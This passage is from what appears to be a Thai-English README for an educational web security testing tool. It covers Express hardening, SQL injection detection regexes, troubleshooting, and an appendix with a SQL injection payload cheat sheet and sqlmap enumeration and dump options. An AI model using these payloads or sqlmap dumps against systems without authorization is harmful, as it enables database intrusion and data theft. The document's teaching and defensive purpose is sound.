            styleSrc: ["'self'", "'unsafe-inline'"],
            imgSrc: ["'self'", "data:", "https:"]
        }
    },
    hsts: {
        maxAge: 31536000,
        includeSubDomains: true,
        preload: true
    }
}));
```

#### 2. Rate Limiting

```javascript
const rateLimit = require('express-rate-limit');

const limiter = rateLimit({
    windowMs: 15 * 60 * 1000, // 15 minutes
    max: 100, // Limit each IP to 100 requests per windowMs
    message: 'Too many requests from this IP'
});

app.use('/api/', limiter);
```

#### 3. Authentication & Authorization

```javascript
const jwt = require('jsonwebtoken');

function authenticateToken(req, res, next) {
    const authHeader = req.headers['authorization'];
    const token = authHeader && authHeader.split(' ')[1];

    if (!token) {
        return res.sendStatus(401);
    }

    jwt.verify(token, process.env.ACCESS_TOKEN_SECRET, (err, user) => {
        if (err) return res.sendStatus(403);
        req.user = user;
        next();
    });
}

// Protected route
app.get('/api/admin/users', authenticateToken, (req, res) => {
    // Only authenticated users can access
});
```

### Testing & Monitoring

#### 1. Automated Security Testing

```javascript
// Security test in CI/CD pipeline
const securityTests = [
    {
        name: 'SQL Injection Test',
        test: () => testSQLInjection(),
        critical: true
    },
    {
        name: 'XSS Test', 
        test: () => testXSS(),
        critical: true
    },
    {
        name: 'CSRF Test',
        test: () => testCSRF(),
        critical: false
    }
];

function runSecurityTests() {
    securityTests.forEach(async (test) => {
        try {
            await test.test();
            console.log(`✅ ${test.name} passed`);
        } catch (error) {
            console.error(`❌ ${test.name} failed:`, error.message);
            if (test.critical) {
                process.exit(1); // Fail the build
            }
        }
    });
}
```

#### 2. Security Monitoring

```javascript
const winston = require('winston');

const securityLogger = winston.createLogger({
    level: 'info',
    format: winston.format.json(),
    transports: [
        new winston.transports.File({ filename: 'logs/security.log' })
    ]
});

// Log suspicious activities
function logSecurityEvent(event, details) {
    securityLogger.warn('Security Event', {
        event: event,
        details: details,
        timestamp: new Date().toISOString(),
        ip: req.ip,
        userAgent: req.get('User-Agent')
    });
}

// Detect potential SQL injection attempts
app.use((req, res, next) => {
    const suspiciousPatterns = [
        /union\s+select/i,
        /or\s+1\s*=\s*1/i,
        /drop\s+table/i,
        /insert\s+into/i
    ];
    
    const queryString = JSON.stringify(req.query) + JSON.stringify(req.body);
    
    suspiciousPatterns.forEach(pattern => {
        if (pattern.test(queryString)) {
            logSecurityEvent('Potential SQL Injection', {
                url: req.url,
                method: req.method,
                query: req.query,
                body: req.body
            });
        }
    });
    
    next();
});
```

---

## 🔧 Troubleshooting

### ปัญหาที่พบบ่อย

#### 1. Python ไม่พบ

**ปัญหา:**
```
Python was not found; run without arguments to install from the Microsoft Store
```

**วิธีแก้:**

**Windows:**
1. ดาวน์โหลด Python จาก https://www.python.org/downloads/
2. ✅ เลือก "Add Python to PATH" ขณะติดตั้ง
3. Restart Command Prompt
4. ทดสอบ: `python --version`

**macOS:**
```bash
# ติดตั้งผ่าน Homebrew
brew install python3

# หรือดาวน์โหลดจาก python.org
```

**Linux:**
```bash
# Ubuntu/Debian
sudo apt update
sudo apt install python3 python3-pip

# CentOS/RHEL
sudo yum install python3 python3-pip
```

#### 2. SQLmap ไม่พบ

**ปัญหา:**
```
python: can't open file 'tools/sqlmap-master/sqlmap.py': [Errno 2] No such file or directory
```

**วิธีแก้:**

**Option 1: Manual Download**
```bash
# ดาวน์โหลดและ extract
git clone https://github.com/sqlmapproject/sqlmap.git tools/sqlmap

# หรือ download zip file และ extract ใน tools/
```

**Option 2: Global Installation**
```bash
pip install sqlmap
# แล้วใช้คำสั่ง: sqlmap -u "..."
```

**Option 3: Auto Download Script**
```bash
node scripts/download-sqlmap.js
```

#### 3. Port 3000 ถูกใช้งาน

**ปัญหา:**
```
Error: listen EADDRINUSE :::3000
```

**วิธีแก้:**

**Option 1: Kill Process ที่ใช้ port 3000**
```bash
# Windows
netstat -ano | findstr :3000
taskkill /PID <PID> /F

# macOS/Linux  
lsof -ti:3000 | xargs kill -9
```

**Option 2: เปลี่ยน Port**
```javascript
// แก้ไขใน server.js
const PORT = process.env.PORT || 3001; // เปลี่ยนจาก 3000 เป็น 3001
```

**Option 3: ใช้ Environment Variable**
```bash
PORT=3001 npm start
```

#### 4. Database Connection Error

**ปัญหา:**
```
Error: SQLITE_CANTOPEN: unable to open database file
```

**วิธีแก้:**
```javascript
// ตรวจสอบสิทธิ์การเขียนไฟล์
const db = new sqlite3.Database(':memory:'); // ใช้ in-memory database

// หรือสร้าง directory สำหรับ database
const fs = require('fs');
const path = require('path');

const dbDir = path.join(__dirname, 'data');
if (!fs.existsSync(dbDir)) {
    fs.mkdirSync(dbDir, { recursive: true });
}

const db = new sqlite3.Database(path.join(dbDir, 'test.db'));
```

#### 5. NPM Package Installation Error

**ปัญหา:**
```
npm ERR! Cannot resolve dependency
```

**วิธีแก้:**
```bash
# Clear npm cache
npm cache clean --force

# Delete node_modules และ package-lock.json
rm -rf node_modules package-lock.json

# Install ใหม่
npm install

# หรือใช้ yarn แทน npm
yarn install
```

#### 6. SQLmap Permission Error

**ปัญหา (Linux/macOS):**
```
Permission denied: './sqlmap.py'
```

**วิธีแก้:**
```bash
# ให้สิทธิ์ execute
chmod +x tools/sqlmap-master/sqlmap.py

# หรือรันผ่าน Python โดยตรง
python tools/sqlmap-master/sqlmap.py -u "..."
```

### การแก้ไขปัญหาเฉพาะ

#### 1. Web Interface ไม่แสดงผล

**ตรวจสอบ:**
```bash
# ตรวจสอบว่า server ทำงาน
curl http://localhost:3000

# ตรวจสอบ static files
ls -la public/

# ตรวจสอบ logs
npm start # ดู console output
```

**แก้ไข:**
```javascript
// เพิ่ม logging ใน server.js
app.use(express.static('public'));
console.log('Static files served from:', path.join(__dirname, 'public'));

// ตรวจสอบ path
app.get('/', (req, res) => {
    console.log('Serving index.html');
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});
```

#### 2. CORS Error ในเบราว์เซอร์

**ปัญหา:**
```
Access to fetch at 'http://localhost:3000/api/user' from origin 'null' has been blocked by CORS policy
```

**แก้ไข:**
```javascript
// เพิ่ม CORS configuration
const cors = require('cors');

app.use(cors({
    origin: ['http://localhost:3000', 'http://127.0.0.1:3000'],
    credentials: true
}));
```

#### 3. SQLite Database Lock

**ปัญหา:**
```
SQLITE_BUSY: database is locked
```

**แก้ไข:**
```javascript
// ปิด database connection อย่างถูกต้อง
process.on('SIGINT', () => {
    db.close((err) => {
        if (err) {
            console.error(err.message);
        }
        console.log('Database connection closed.');
        process.exit(0);
    });
});

// ใช้ connection pooling
const sqlite3 = require('sqlite3').verbose();
const db = new sqlite3.Database(':memory:', sqlite3.OPEN_READWRITE | sqlite3.OPEN_CREATE);
```

### การตรวจสอบระบบ

#### System Health Check Script

```javascript
// health-check.js
const http = require('http');
const { execSync } = require('child_process');

async function healthCheck() {
    console.log('🔍 System Health Check\n');
    
    // Check Node.js
    try {
        const nodeVersion = execSync('node --version', { encoding: 'utf8' });
        console.log(`✅ Node.js: ${nodeVersion.trim()}`);
    } catch (error) {
        console.log('❌ Node.js not found');
    }
    
    // Check Python
    try {
        const pythonVersion = execSync('python --version', { encoding: 'utf8' });
        console.log(`✅ Python: ${pythonVersion.trim()}`);
    } catch (error) {
        console.log('❌ Python not found');
    }
    
    // Check SQLmap
    try {
        const sqlmapVersion = execSync('python tools/sqlmap-master/sqlmap.py --version', { encoding: 'utf8' });
        console.log(`✅ SQLmap: ${sqlmapVersion.trim()}`);
    } catch (error) {
        console.log('❌ SQLmap not found');
    }
    
    // Check Server
    try {
        await new Promise((resolve, reject) => {
            const req = http.get('http://localhost:3000/api/endpoints', (res) => {
                console.log(`✅ Server: Running on port 3000`);
                resolve();
            });
            req.on('error', reject);
            req.setTimeout(5000, () => reject(new Error('Timeout')));
        });
    } catch (error) {
        console.log('❌ Server not responding');
    }
    
    console.log('\n🏁 Health check completed');
}

healthCheck().catch(console.error);
```

### การใช้งาน Debug Mode

```javascript
// เพิ่ม debug logging
const DEBUG = process.env.DEBUG === 'true';

function debugLog(...args) {
    if (DEBUG) {
        console.log('[DEBUG]', new Date().toISOString(), ...args);
    }
}

// ใช้งาน
debugLog('Processing request:', req.method, req.url);

// รัน server ใน debug mode
// DEBUG=true npm start
```

---

## 📚 ภาคผนวก

### SQL Injection Cheat Sheet

#### Basic Payloads

**Boolean-based:**
```sql
1 OR 1=1
1 AND 1=1
1 OR 'a'='a'
1' OR '1'='1
1" OR "1"="1
```

**Union-based:**
```sql
1 UNION SELECT 1,2,3
1 UNION SELECT NULL,NULL,NULL
1' UNION SELECT 1,2,3--
1 UNION ALL SELECT 1,2,3
```

**Error-based:**
```sql
1'
1"
1 AND (SELECT COUNT(*) FROM users)>0
1 AND 1=CONVERT(int,(SELECT @@version))
```

**Time-based:**
```sql
1; WAITFOR DELAY '00:00:05'--
1 AND (SELECT sleep(5))
1' AND (SELECT SLEEP(5))--
```

#### Database-specific Payloads

**SQLite:**
```sql
1 UNION SELECT sql FROM sqlite_master
1 UNION SELECT name FROM sqlite_master WHERE type='table'
```

**MySQL:**
```sql
1 UNION SELECT user(),version(),database()
1 UNION SELECT table_name FROM information_schema.tables
```

**PostgreSQL:**
```sql
1 UNION SELECT current_user,version()
1 UNION SELECT tablename FROM pg_tables
```

**SQL Server:**
```sql
1 UNION SELECT @@version,user_name(),db_name()
1 UNION SELECT name FROM sysobjects WHERE xtype='U'
```

### SQLmap Parameters Reference

#### Basic Options
```bash
-u URL                    # Target URL
--data="param=value"      # POST data
--cookie="name=value"     # Cookie data
--headers="Name: Value"   # Extra headers
```

#### Detection Options
```bash
--level=LEVEL            # Level of tests (1-5)
--risk=RISK              # Risk of tests (1-3)  
--technique=TECH         # SQL techniques (BEUSTQ)
--dbms=DBMS              # Force DBMS type
```

#### Enumeration Options
```bash
--dbs                    # Enumerate databases
--tables                 # Enumerate tables
--columns                # Enumerate columns
--dump                   # Dump table data
--dump-all               # Dump all databases
```

#### Performance Options
```bash
--threads=THREADS        # Max threads (1-10)
--time-sec=TIMESEC       # Time delay for blind (5)
--timeout=TIMEOUT        # Connection timeout (30)
--retries=RETRIES        # Connection retries (3)
```

### Security Testing Checklist

#### Pre-Testing
- [ ] เตรียม isolated test environment
- [ ] Backup ข้อมูลสำคัญ
- [ ] ได้รับอนุญาตในการทดสอบ
- [ ] แจ้งทีมที่เกี่ยวข้อง

#### During Testing
- [ ] Monitor system performance
- [ ] Log all testing activities
- [ ] Document findings
- [ ] Take screenshots/evidence

#### Post-Testing
- [ ] Verify no damage to system
- [ ] Clean up test artifacts
- [ ] Generate comprehensive report
- [ ] Present findings to stakeholders

### Compliance & Legal

#### Legal Considerations
- **Authorization**: ได้รับอนุญาตอย่างเป็นลายลักษณ์อักษร
- **Scope**: กำหนดขอบเขตการทดสอบอย่างชัดเจน
- **Documentation**: บันทึกทุกขั้นตอนการทดสอบ
- **Confidentiality**: รักษาความลับข้อมูลที่ค้นพบ

#### Compliance Standards
- **OWASP Top 10**: Standard vulnerability list
- **PCI DSS**: Payment card industry standards
- **ISO 27001**: Information security management
- **NIST**: Cybersecurity framework

### Additional Resources

#### Learning Resources
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [SQLmap User Manual](https://github.com/sqlmapproject/sqlmap/wiki/Usage)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security/sql-injection)

#### Practice Platforms
- **DVWA** - Damn Vulnerable Web Application
- **WebGoat** - OWASP WebGoat
- **bWAPP** - Buggy Web Application
- **Mutillidae** - OWASP Mutillidae

#### Professional Tools
- **Burp Suite Professional** - Web application security testing
- **OWASP ZAP** - Free security testing proxy
- **Nessus** - Vulnerability scanner
- **Metasploit** - Penetration testing framework

---

## 📄 License & Credits

### License
MIT License - สำหรับการศึกษาและทดสอบเท่านั้น

### Credits
- **SQLmap Project** - Automatic SQL injection tool
- **OWASP Foundation** - Security knowledge and resources
- **Express.js** - Web application framework
- **SQLite** - Database engine

### Disclaimer

```
⚠️  LEGAL DISCLAIMER ⚠️

This tool is designed for educational and authorized security testing purposes only.

- Only use on systems you own or have explicit permission to test
- Unauthorized testing is illegal and unethical
- The authors are not responsible for misuse of this tool
- Always follow responsible disclosure practices
- Respect privacy and confidentiality

Use at your own risk and responsibility.
```

---

*สร้างโดย: Web Security Testing Tool Project*  
*วันที่: ${new Date().toLocaleDateString('th-TH')}*  
*เวอร์ชัน: 1.0.0*